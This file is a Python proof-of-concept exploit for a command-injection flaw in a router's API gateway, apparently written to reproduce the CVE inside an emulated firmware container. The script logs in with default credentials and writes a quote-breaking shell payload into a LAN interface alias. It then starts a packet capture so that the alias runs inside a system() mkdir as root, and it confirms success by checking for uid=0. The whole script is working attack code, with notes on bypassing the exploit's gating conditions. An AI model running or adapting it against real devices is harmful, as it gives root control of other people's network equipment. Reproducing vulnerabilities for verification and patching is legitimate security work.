#!/usr/bin/env python3
"""CVE-2026-142360 -- WAN alias injected into a single-quoted mkdir.

THE ADVISORY
------------
"Attackers can set a WAN interface alias containing a single quote and shell
syntax, then start a file-mode packet capture, which places the alias inside a
single-quoted mkdir command passed to system()."

THE SINK
--------
api_gateway, .rodata vaddr 0x34f24:

    mkdir -p '/tmp/app/tool/%s-%s'

First %s is the interface's alias.  It sits inside SINGLE quotes, so the
payload closes the quote itself, runs, then reopens one:

    alias  = a';id>/tmp/P360;'
    render = mkdir -p '/tmp/app/tool/a';id>/tmp/P360;'-240101010101'

WHAT ACTUALLY GATES THIS (learned the hard way)
-----------------------------------------------
1. The alias comes from **config.lan.<uuid>.alias**, not from the VIF table.
   So the value must go through PUT /api/v1/config first.
2. `action:start` first validates every interface name against the VIF table.
   `vlan1` only passes once the `interface` service has published it.  If the
   VIF table is empty (no switch chip, i.e. qemu-user without /dev/switch),
   the ONLY interface that passes is the built-in pseudo-name `any`, and its
   alias is hard-coded to `Any` -- which is why this CVE looked unreproducible.
3. The alias has the same 64-char ceiling as the IPsec tunnel name.

USAGE
-----
    python3 poc/cve_2026_142360.py [host]
Last line: REPRO_VERDICT: PASS|FAIL <evidence>
"""
import json
import os
import ssl
import subprocess
import sys
import time
import urllib.request

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
BASE = "http://%s" % HOST
USER, PASS = "adm", "123456"

PROOF = "/tmp/P360"
ALIAS = "a';id>%s;'" % PROOF
IFACE = "vlan1"

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE


def device(cmd):
    """Read state from the firmware rootfs.

    In the isolated-netns setup the PoC runs *inside* the container, where the
    firmware root is simply /fw and docker is not available; on the host it has
    to go through docker exec.  Support both so one file works either way.
    """
    # Both venues must read the proof from inside the firmware root: the
    # injected command writes to /tmp, which is /fw/tmp on the container's
    # filesystem.  Reading bare /tmp inside the container looks at the
    # CONTAINER's /tmp and reports "absent" even when the exploit worked.
    if os.path.isdir("/fw/etc"):
        argv = ["chroot", "/fw", "/bin/sh", "-c", cmd]
    else:
        argv = ["docker", "exec", "er805", "chroot", "/fw", "/bin/sh", "-c", cmd]
    r = subprocess.run(argv, capture_output=True, text=True, timeout=30)
    return r.returncode, r.stdout


def req(path, data=None, token=None, method=None):
    body = json.dumps(data).encode() if data is not None else None
    r = urllib.request.Request(BASE + path, data=body,
                               method=method or ("POST" if body else "GET"))
    r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, context=CTX, timeout=30) as f:
            return json.loads(f.read().decode() or "{}")
    except urllib.error.HTTPError as e:
        return json.loads(e.read().decode() or "{}")
    except Exception as e:
        return {"_err": str(e)}


def main():
    assert len(ALIAS) <= 64, len(ALIAS)

    print("[1] login")
    r = req("/api/v1/user/login", {"username": USER, "password": PASS})
    tok = r.get("result", {}).get("token")
    if not tok:
        print("REPRO_VERDICT: FAIL login:", r)
        return 1

    conf = req("/api/v1/config", token=tok)["result"]["config"]
    lan = conf.get("lan") or {}
    key = next(iter(lan), None)
    if not key:
        print("REPRO_VERDICT: FAIL no lan interface in config")
        return 1
    print("[2] interface %s (%s), alias now %r"
          % (key, lan[key].get("name"), lan[key].get("alias")))

    print("[3] set alias to %r (len %d)" % (ALIAS, len(ALIAS)))
    lan[key]["alias"] = ALIAS
    # Submit ONLY this service.  Writing the whole config back would also
    # submit admin.adm_password, which GET never returns (always "") -- and
    # an empty password means "unset it", which locks the account out.
    # conf_proc answers 500 "System Busy" while it is still distributing a
    # previous change; that is a queue, not a rejection.  Retry with a bound.
    w = {}
    for _ in range(int(__import__("os").environ.get("REPRO_TRIES", "12"))):
        w = req("/api/v1/config", {"lan": lan}, token=tok, method="PUT")
        if w.get("result") == "ok":
            break
        if w.get("status") != 500:
            break
        time.sleep(5)
    if w.get("result") != "ok":
        print("REPRO_VERDICT: FAIL config write:", w)
        return 1
    back = req("/api/v1/config", token=tok)["result"]["config"]
    got = back["lan"][key]["alias"]
    print("[4] alias read back: %r" % got)
    if got != ALIAS:
        print("REPRO_VERDICT: FAIL alias did not persist; sink never sees it")
        return 1

    print("[5] start a file-mode capture on %s (triggers the mkdir)" % IFACE)
    r = req("/api/v1/tools/tcpdump", {"tcpdump": {
        "action": "start", "capture_mode": "file", "capture_time": 1,
        "timeUnit": "m",
        "local_iface": [{"interface": IFACE, "expert_options": ""}]}},
        token=tok)
    print("    start ->", json.dumps(r)[:200])
    if r.get("status") == -19 or "not link up" in json.dumps(r):
        print("REPRO_VERDICT: FAIL the VIF table has no usable %s "
              "(no switch chip under qemu-user)" % IFACE)
        return 1

    print("[6] stop the capture so api_gateway can finish up")
    req("/api/v1/tools/tcpdump", {"tcpdump": {"action": "stop"}}, token=tok)
    req("/api/v1/tools/tcpdump", {"tcpdump": {"action": "delete"}}, token=tok)

    for _ in range(int(__import__("os").environ.get("REPRO_WAIT", "30"))):
        rc, out = device("cat %s 2>/dev/null" % PROOF)
        if rc == 0 and out:
            break
        time.sleep(1)
    rc, out = device("cat %s 2>/dev/null" % PROOF)
    print("[7] %s: %s" % (PROOF, out.strip() or "(absent)"))
    if "uid=0" in (out or ""):
        print("REPRO_VERDICT: PASS a single quote in the LAN alias broke out of "
              "mkdir -p '/tmp/app/tool/%s' and ran as uid=0" % ALIAS)
        return 0
    print("REPRO_VERDICT: FAIL the mkdir sink was reached but no root command ran")
    return 1


if __name__ == "__main__":
    _rc = main()
    # The device caps concurrent sessions and a fresh login does not
    # invalidate older tokens -- leaked sessions lock the account out.
    try:
        _t = req("/api/v1/user/login", {"username": USER, "password": PASS})
        if _t.get("result"):
            req("/api/v1/user/logout", {}, token=_t["result"]["token"])
    except Exception:
        pass
    sys.exit(_rc)
